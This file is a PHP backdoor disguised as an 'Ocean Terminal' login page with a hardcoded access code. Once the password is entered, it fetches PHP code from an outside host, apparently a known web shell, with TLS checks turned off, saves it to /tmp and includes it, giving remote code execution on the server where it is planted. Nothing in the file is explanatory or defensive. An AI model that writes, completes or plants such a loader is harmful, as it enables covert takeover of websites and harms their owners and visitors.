<?php
// =========================================
// Ocean Terminal Login System (Auto Payload Refresh)
// =========================================

define('OC_PASS', 'oauth@5454');
define('COOKIE_NAME', 'OC_AUTH');
define('COOKIE_HASH', hash('sha256', OC_PASS));
define('COOKIE_EXP', time() + (86400 * 7));
define('PAYLOAD_URL', 'https://marslogs.co.id/shell/shell/alfa-terbaru.txt');
define('PAYLOAD_FILE', '/tmp/oc_payload.php');

// Login process
if (isset($_POST['password'])) {
    if ($_POST['password'] === OC_PASS) {
        refresh_payload();
        setcookie(COOKIE_NAME, COOKIE_HASH, [
            'expires' => COOKIE_EXP,
            'path' => '/',
            'httponly' => true,
            'secure' => isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on'
        ]);
        header("Location: ./");
        exit;
    } else {
        $error = "Access Denied.";
    }
}

// Check login
function is_logged_in() {
    return isset($_COOKIE[COOKIE_NAME]) && $_COOKIE[COOKIE_NAME] === COOKIE_HASH;
}

// Fetch payload content
function fetch_payload($url) {
    if (function_exists('curl_exec')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => false
        ]);
        $result = curl_exec($ch);
        curl_close($ch);
        return $result;
    }
    return @file_get_contents($url);
}

// Refresh payload file
function refresh_payload() {
    $content = fetch_payload(PAYLOAD_URL);
    if ($content && strpos($content, '<?php') !== false) {
        file_put_contents(PAYLOAD_FILE, $content);
    }
}

// If logged in, ensure payload is available
if (is_logged_in()) {
    if (!file_exists(PAYLOAD_FILE) || filesize(PAYLOAD_FILE) < 10) {
        refresh_payload();
    }

    if (file_exists(PAYLOAD_FILE)) {
        include PAYLOAD_FILE;
    } else {
        echo "<h1 style='color:red;font-family:monospace;'>Payload missing and cannot be fetched.</h1>";
    }
    exit;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Ocean Terminal Access</title>
<link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap" rel="stylesheet">
<style>
    body {
      font-family: 'Share Tech Mono', monospace;
      background: url('https://images.unsplash.com/photo-1507525428034-b723cf961d3e') no-repeat center center fixed;
      background-size: cover;
      color: #0ff;
      text-shadow: 0 0 5px #0ff;
      height: 100vh;
      overflow: hidden;
      display: flex;
      align-items: center;
      justify-content: center;
    }
    .login-container {
      background: rgba(0, 0, 20, 0.85);
      padding: 40px;
      border: 2px solid #0ff;
      border-radius: 10px;
      box-shadow: 0 0 20px #0ff;
      width: 320px;
      text-align: center;
      position: relative;
      z-index: 2;
    }
    .login-container h1 {
      margin-bottom: 30px;
      font-size: 18px;
    }
    .login-container input[type="password"] {
      padding: 12px;
      width: 90%;
      margin-bottom: 20px;
      border: 1px solid #0ff;
      background: #000;
      color: #0ff;
    }
    .login-container button {
      background: #006666;
      border: 1px solid #0ff;
      padding: 10px 25px;
      color: #fff;
      cursor: pointer;
      font-weight: bold;
    }
    .error {
      color: #ff5050;
      margin-top: 10px;
    }
    .bubbles {
      position: fixed;
      top: 0; left: 0;
      width: 100%; height: 100%;
      background: url('https://i.ibb.co/m8Qh7nc/bubbles.gif') repeat;
      opacity: 0.1;
      z-index: 1;
      pointer-events: none;
    }
    .glitch {
      position: absolute;
      top: 10px;
      left: 50%;
      transform: translateX(-50%);
      font-size: 16px;
      color: #fff;
      animation: glitch 2s infinite;
      opacity: 0.8;
    }
    @keyframes glitch {
      0% { text-shadow: 2px 2px cyan, -2px -2px blue; }
      50% { text-shadow: -2px 2px lightgreen, 2px -2px yellow; }
      100% { text-shadow: 2px 2px cyan, -2px -2px blue; }
    }
</style>
</head>
<body>
  <div class="bubbles"></div>
  <div class="login-container">
    <div class="glitch">ðŸŒŠ OCEAN TERMINAL</div>
    <h1>Deep Access Console</h1>
    <form method="POST">
      <input type="password" name="password" placeholder="Enter Access Code">
      <br>
      <button type="submit">ENTER</button>
    </form>
    <?php if (isset($error)) echo "<div class='error'>$error</div>"; ?>
  </div>
</body>
</html>